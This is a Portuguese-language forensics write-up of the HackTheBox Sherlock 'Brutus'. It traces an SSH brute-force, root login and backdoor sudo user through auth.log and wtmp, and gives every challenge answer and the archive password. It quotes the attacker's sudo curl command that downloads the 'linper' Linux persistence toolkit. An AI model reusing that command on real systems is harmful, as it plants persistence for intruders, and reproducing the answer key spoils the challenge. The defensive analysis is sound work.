# HackTheBox — Brutus (Sherlock / DFIR)

**Categoria:** DFIR · **Dificuldade:** Very Easy · **Plataforma:** HackTheBox (Sherlocks)

Primeiro **Sherlock** (blue team / forense): investigar um brute-force SSH num servidor
Confluence analisando `auth.log` + `wtmp`. São 8 perguntas, respondidas com `grep` + um
parser de `wtmp`.

> Pegadinha: o zip dos Sherlocks usa a senha **`hacktheblue`** (não `hackthebox`) e é cifrado
> em **AES** — precisa de `7z x -phacktheblue`; o `unzip` padrão não abre (método 99).

## Investigação

**1. IP do brute-force** — o IP com dezenas de falhas de senha:
```
$ grep "Failed password" auth.log | grep -oE "from [0-9.]+" | sort | uniq -c | sort -rn
     48 from 65.2.161.68
```

**2. Conta comprometida** (login aceito vindo do mesmo IP):
```
$ grep "Accepted" auth.log
... Accepted password for root from 65.2.161.68 ...
```

**3. Login manual (UTC)** — vem do `wtmp` (difere ~1s do auth.log). O `wtmp` é binário;
usei o parser `utmp.py` do próprio desafio (ou `utmpdump` / `last -f`):
```
root  pts/1  65.2.161.68  ->  2024-03-06 06:32:45
```
(atenção ao fuso: se a VM está em EST, some +5h para chegar no UTC)

**4. Nº da sessão SSH** — do `systemd-logind`:
```
$ grep "New session" auth.log
... New session 37 of user root.
```

**5. Persistência (novo usuário com sudo):**
```
$ grep -E "useradd|usermod" auth.log
... new user: name=cyberjunkie ...
... add 'cyberjunkie' to group 'sudo' ...
```

**6. MITRE ATT&CK** — criar conta local para persistência = **T1136.001** (Create Account:
Local Account).

**7. Fim da 1ª sessão** (auth.log): `Session 37 logged out` -> `2024-03-06 06:37:24`.

**8. Comando sudo / download malicioso:**
```
$ grep "sudo:" auth.log
... cyberjunkie ... COMMAND=/usr/bin/curl https://raw.githubusercontent.com/montysecurity/linper/main/linper.sh
```
(`linper` = toolkit de persistência em Linux)

## Correção (defesa)

- **Fail2ban / rate-limiting** no SSH; `PermitRootLogin no` e autenticação só por **chave**.
- Alertar em **criação de usuário** e **adição ao grupo sudo** (SIEM nos eventos
  `useradd`/`usermod`).
- Monitorar `curl`/`wget` sob `sudo` baixando scripts externos.
- Centralizar e proteger `auth.log`/`wtmp` — atacante tenta apagá-los para destruir a trilha.

Lição blue-team: um brute-force "simples" vira comprometimento total quando root aceita
senha e os logs não são monitorados. A trilha estava toda lá — bastava ler.
